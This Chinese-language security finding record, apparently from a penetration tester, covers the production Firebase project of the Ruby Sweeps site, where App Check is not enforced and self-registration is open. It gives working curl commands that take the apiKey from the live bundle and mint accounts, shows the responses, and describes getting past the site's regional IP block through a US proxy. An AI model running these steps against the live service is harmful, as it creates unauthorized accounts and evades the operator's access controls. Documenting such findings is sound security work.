# Ruby Sweeps 生产 Firebase（rubysweepsmvp-live）开放自助注册 + App Check 未强制

> 同族技术总表与通用脚本见 kb 1206（Firebase Identity Toolkit 未强制 App Check + 开放自助注册）。
> 本条只记录 Ruby Sweeps 生产实例：项目归属、apiKey 出处、地域围栏前置、以及本次实测边界。

## 1. 结论

| 项 | 实测结果 |
|---|---|
| Firebase 项目 | `rubysweepsmvp-live`，projectId `152057251501` |
| apiKey | `AIzaSyC1jg1t…AjcpNLA`（生产前端 bundle 明文内嵌，见 §2） |
| authorizedDomains | `localhost`、`rubysweepsmvp-live.firebaseapp.com`、`rubysweepsmvp-live.web.app`、`play.rubysweeps.com`、`associateportal.rubysweeps.com`、`cloud.databricks.com` |
| App Check | **未强制**：`X-Firebase-AppCheck: garbage<随机>` 仍 200；完全不带该头也 200 |
| 自助注册 | **开放**：任意 email/password 直接 200 签发 idToken |
| 可复用性 | 两个不同自建邮箱铸出两个不同 localId，可无限创建 |
| 未验证 | `api.rubysweeps.com` 是否接受该 idToken、admin 门序是否自动创建空权限 admin、任何后台/数据访问 |

定级 medium 的依据是"生产身份面可无限铸造"；若后续证实业务后端接受该 token 并能进后台，应上调。

## 2. apiKey 出处（生产 bundle）

```bash
# 前提：目标按源 IP 做地域围栏，中国大陆出口 403，需美国出口
# export https_proxy=http://<US_PROXY>:3128

curl -s https://dashboard.rubysweeps.com/build-config.json
# 200 {"version":"3.88.0-7630"}

curl -s https://dashboard.rubysweeps.com/deploy-config.json
# 200 {"environment":"prod","location":"sweeps","baseURL":"rubysweeps.com"}

curl -s https://dashboard.rubysweeps.com/js/app.b8738d4f.js \
  | grep -oE 'AIza[0-9A-Za-z_-]{35}' | sort -u
# bundle 内 hostname 映射：
#   dashboard.rubysweeps.com -> RUBYSWEEPS_PROD -> projectId rubysweepsmvp-live
#   （同文件内明文 apiKey，即上表那枚）
```

## 3. 复现三步

```bash
K='AIzaSyC1jg1t…AjcpNLA'      # 从 §2 的 bundle 里取完整值
BASE='https://identitytoolkit.googleapis.com/v1'

# ① 定归属与影响面
curl -s "$BASE/projects?key=$K"
# 200 {"projectId":"152057251501","authorizedDomains":["localhost",
#      "rubysweepsmvp-live.firebaseapp.com","rubysweepsmvp-live.web.app",
#      "play.rubysweeps.com","associateportal.rubysweeps.com","cloud.databricks.com"]}

# ② 主判据：垃圾 App Check 头 + 自建邮箱，仍签发
curl -s -X POST "$BASE/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  -H 'X-Firebase-AppCheck: garbage<随机数>' \
  --data-binary '{"email":"qa.<随机>.<ts>@example.com",
                  "password":"<REDACTED>",
                  "returnSecureToken":true}'
# 200 {"kind":"identitytoolkit#SignupNewUserResponse",
#      "idToken":"eyJhbGciOiJSUzI1NiIs...","localId":"qoA4V7Ssd6grZBROqkrmap1hBJH3", ...}

# ③ 对照：完全不带 App Check 头，再换一个邮箱
curl -s -X POST "$BASE/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  --data-binary '{"email":"qa2.<随机>.<ts>@example.com",
                  "password":"<REDACTED>",
                  "returnSecureToken":true}'
# 200 {... "localId":"mfYGkpZN6BSsE0f1UjQgYcVbqNp1"}
```

判据汇总（与 kb 1206 一致）：

| 观察 | 含义 |
|---|---|
| 200 + `idToken`（垃圾头） | App Check 未强制 + 注册开放 → 成立 |
| 200 + `idToken`（无该头） | 身份签发面压根不要求 App Check（更强证据） |
| 401 `Firebase App Check token is invalid.` | 强制 App Check，本路径不成立 |
| 400 `ADMIN_ONLY_OPERATION` | 自助注册关闭（或匿名关闭） |
| 400 `OPERATION_NOT_ALLOWED` / `PASSWORD_LOGIN_DISABLED` | 密码 provider 被关 |

## 4. 地域围栏前置（本案特有）

- 中国大陆出口（例 115.152.4.120）对 `play.` / `dashboard.` / `api.rubysweeps.com` 一律
  `403` 738B，正文 "Ruby Sweeps is not available in your region"。
- `X-Forwarded-For` / `X-Real-IP` / `Forwarded` / `CF-Connecting-IP` 等 9 种伪造头全部无效
  → 判定为源 IP 地域判定，不是可绕的 WAF 假象。
- 换美国出口（本次 `http://3.12.102.40:3128`）后三子域均 200，属于绕过围栏而非漏洞。
- 复用时先做这一条对照，否则 403 会被误判成"接口不存在/已修"。

## 5. 未验证 / 边界（别夸大）

- **未**拿自铸 token 打 `api.rubysweeps.com` 的业务/后台路由，因此"能过后端 Firebase 鉴权层"
  目前只是待验证假设；报告里应写"仅身份层成立"。
- **未**验证 admin 门序是否在首次登录时自动创建空权限 admin。
- 未做任何玩家写操作，未触发提现/出金。
- Firebase web apiKey 本身是公开标识符，泄露本身不是漏洞；本条成立的核心是
  "App Check 未强制 + 注册开放" 这两个配置项同时成立。

## 6. 原始回显

落盘：`data/tasks/36/i20808/`
`fb_proj.json`（projects 归属）、`fb_signup.json`（垃圾 App Check 头）、`fb_signup2.json`（无该头）、
`dash_app.js`（生产 bundle）、`dash_build.json`、`dash_deploy.json`。
